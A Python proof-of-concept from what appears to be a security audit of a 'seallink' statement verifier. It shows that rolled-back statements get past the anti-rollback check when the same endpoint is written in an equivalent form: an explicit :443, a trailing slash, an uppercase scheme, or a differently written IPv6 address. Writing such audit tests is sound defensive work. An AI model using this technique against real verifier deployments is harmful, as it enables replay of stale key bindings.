#!/usr/bin/env python3
"""
PoC for H-S1-08 (Class I — Confirmed Spec + Implementation Exploit, MEDIUM):
TransportBindingSubject subject_scope_key Lacks Endpoint Canonicalization (Default Port
`:443`, Trailing `/`, Scheme Case `HTTPS://`, IPv6 Compression/Case), Enabling
End-to-End statement-head Anti-Rollback Partition Splitting in FencedJournal.

Demonstrates against unmodified tools/seallink_verifier.py with strict Draft 2020-12
JSON Schema validation ENABLED:
  1. Verifier admits a `transport-binding` statement at `seq=5` for
     `endpoint="https://example.com"`, recording a `statement-head` watermark at `seq=5`.
  2. Negative control: Replaying/rolling back `seq=1` for the identical string
     `endpoint="https://example.com"` is REFUSED with `MANIFEST_ROLLBACK`.
  3. Exploit: Presenting `seq=1` for equivalent RFC 3986 endpoints
     - `https://example.com:443` (explicit default port),
     - `https://example.com/` (trailing slash),
     - `HTTPS://example.com` (uppercase scheme),
     ALL **ADMIT** into separate `statement-head` watermarks because
     `_statement_subject_scope_key()` (seallink_verifier.py:433-460) hashes raw
     `subject["endpoint"]` verbatim!
  4. Same exploit on IPv6: after `seq=5` on `https://[2001:4860:4860::8888]`, rolled-back
     `seq=1` on `https://[2001:4860:4860:0::8888]` and `https://[2001:4860:4860::8888]:443`
     ALL **ADMIT**!
"""

from __future__ import annotations

import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def _make_chain_with_issuer(v: sv.Tier1Verifier, owner_sk: bytes, role_sk: bytes) -> tuple[sv.ChainView, dict]:
    op_pol = {"kind": "key", "pk": sl.compressed_pubkey(owner_sk)}
    role_x = sl.xonly_pubkey(role_sk)
    reg = {"txid": "11" * 32, "vout": 0}
    name_rec = sv.make_name_history("id/alice", reg, op_pol, {"link": {"grant": role_x}})
    tip_h = 750000
    now = 1770000010
    tip_hash = "99" * 32
    bh_748000 = "88" * 32
    bh_749000 = "77" * 32
    btimes = {str(tip_h): now - 60, "748000": now - 1200000, "749000": now - 600000}
    blks = {tip_hash: tip_h, bh_748000: 748000, bh_749000: 749000}
    bh_by_h = {748000: bh_748000, 749000: bh_749000}
    for u in name_rec["updates"]:
        uh = u["confirmed_height"]
        u["block_hash"] = bh_by_h[uh]
        u["block_time"] = btimes[str(uh)]
    ch_dict = {
        "best_header_height": tip_h,
        "block_times": btimes,
        "blocks": blks,
        "clock_watermark": now - 100,
        "comparison_peers": [
            {"hash_at_tip": tip_hash, "healthy": True, "height": tip_h, "id": "p1"},
            {"hash_at_tip": tip_hash, "healthy": True, "height": tip_h, "id": "p2"},
        ],
        "credible_utc_interval": [now - 10, now + 10],
        "genesis": v.pinned_genesis,
        "in_ibd": False,
        "names": {"id/alice": name_rec},
        "network": "main",
        "node_reachable": True,
        "now": now,
        "observation_bracket": {
            "consistent": True,
            "end": {"hash": tip_hash, "height": tip_h},
            "start": {"hash": tip_hash, "height": tip_h},
        },
        "tip_first_sight": now - 30,
        "tip_hash": tip_hash,
        "tip_header_time": now - 60,
        "tip_height": tip_h,
        "tip_median_time_past": now - 300,
        "txindex": True,
        "txs": {},
    }
    issuer_pin = {"name": "id/alice", "owner_policy": op_pol, "registration": reg}
    return sv.ChainView(ch_dict), issuer_pin


def _mk_tb_stmt(genesis: str, issuer_pin: dict, role_sk: bytes, endpoint: str, seq: int, spki_hex: str) -> dict:
    sp = {
        "genesis": genesis,
        "issuer": issuer_pin,
        "network": "main",
        "not_after": 1770086400,
        "not_before": 1770000000,
        "seq": seq,
        "statement_kind": "transport-binding",
        "subject": {
            "endpoint": endpoint,
            "key_alg": "sha256-spki",
            "key_hex": spki_hex,
            "transport": "https-tls-spki",
        },
        "type": "seallink-statement/1",
    }
    return sl.sign_envelope(sp, [role_sk])


def main() -> None:
    assert sv.jsonschema_available(), "strict Draft 2020-12 jsonschema must be available"
    v_core = sv.Tier1Verifier(enforce_schemas=True, require_jsonschema=True, enabled_modules={"core"})
    owner_sk = sl.deterministic_privkey("h-s1-08-owner")
    role_sk = sl.deterministic_privkey("h-s1-08-role")
    chain, issuer_pin = _make_chain_with_issuer(v_core, owner_sk, role_sk)
    journal = sv.FencedJournal("aa" * 32, chain_scope=("main", v_core.pinned_genesis))

    # 1. Admit seq=5 on canonical https://example.com with new SPKI key
    s_new = _mk_tb_stmt(v_core.pinned_genesis, issuer_pin, role_sk, "https://example.com", seq=5, spki_hex="bb" * 32)
    r_new = v_core.verify_statement(s_new, chain, journal=journal)
    assert r_new.verdict == "ADMIT", f"expected honest seq=5 ADMIT, got {r_new}"

    # 2. Negative control: rolled-back seq=1 on IDENTICAL endpoint string MUST refuse MANIFEST_ROLLBACK!
    s_old_same = _mk_tb_stmt(v_core.pinned_genesis, issuer_pin, role_sk, "https://example.com", seq=1, spki_hex="cc" * 32)
    r_nc = v_core.verify_statement(s_old_same, chain, journal=journal)
    assert r_nc.verdict == "REFUSE" and r_nc.refusal_code == "MANIFEST_ROLLBACK", f"expected MANIFEST_ROLLBACK, got {r_nc}"

    # 3. Exploit: rolled-back seq=1 on equivalent URI forms ALL ADMIT as distinct statement-head watermarks!
    equiv_dns_endpoints = [
        "https://example.com:443",
        "https://example.com/",
        "HTTPS://example.com",
    ]
    for ep in equiv_dns_endpoints:
        s_rb = _mk_tb_stmt(v_core.pinned_genesis, issuer_pin, role_sk, ep, seq=1, spki_hex="cc" * 32)
        r_rb = v_core.verify_statement(s_rb, chain, journal=journal)
        assert r_rb.verdict == "ADMIT", f"expected anti-rollback partition bypass on {ep!r}, got {r_rb}"

    # 4. Exploit on IPv6 literal forms: seq=5 on compressed -> seq=1 on uncompressed / default-port ADMITS!
    s_v6_new = _mk_tb_stmt(v_core.pinned_genesis, issuer_pin, role_sk, "https://[2001:4860:4860::8888]", seq=5, spki_hex="dd" * 32)
    assert v_core.verify_statement(s_v6_new, chain, journal=journal).verdict == "ADMIT"
    for ep_v6 in ("https://[2001:4860:4860:0::8888]", "https://[2001:4860:4860::8888]:443", "https://[2001:4860:4860::8888]/"):
        s_v6_rb = _mk_tb_stmt(v_core.pinned_genesis, issuer_pin, role_sk, ep_v6, seq=1, spki_hex="ee" * 32)
        r_v6_rb = v_core.verify_statement(s_v6_rb, chain, journal=journal)
        assert r_v6_rb.verdict == "ADMIT", f"expected IPv6 anti-rollback partition bypass on {ep_v6!r}, got {r_v6_rb}"

    # Verify journal actually recorded 8 distinct statement-head partitions for just 2 logical origins!
    assert len(journal.statement_heads) == 8, f"expected 8 statement_heads, got {len(journal.statement_heads)}"

    print("PASS H-S1-08: End-to-end statement-head anti-rollback bypass across 4 DNS + 4 IPv6 equivalent URI variants and MANIFEST_ROLLBACK negative control verified.")


if __name__ == "__main__":
    main()
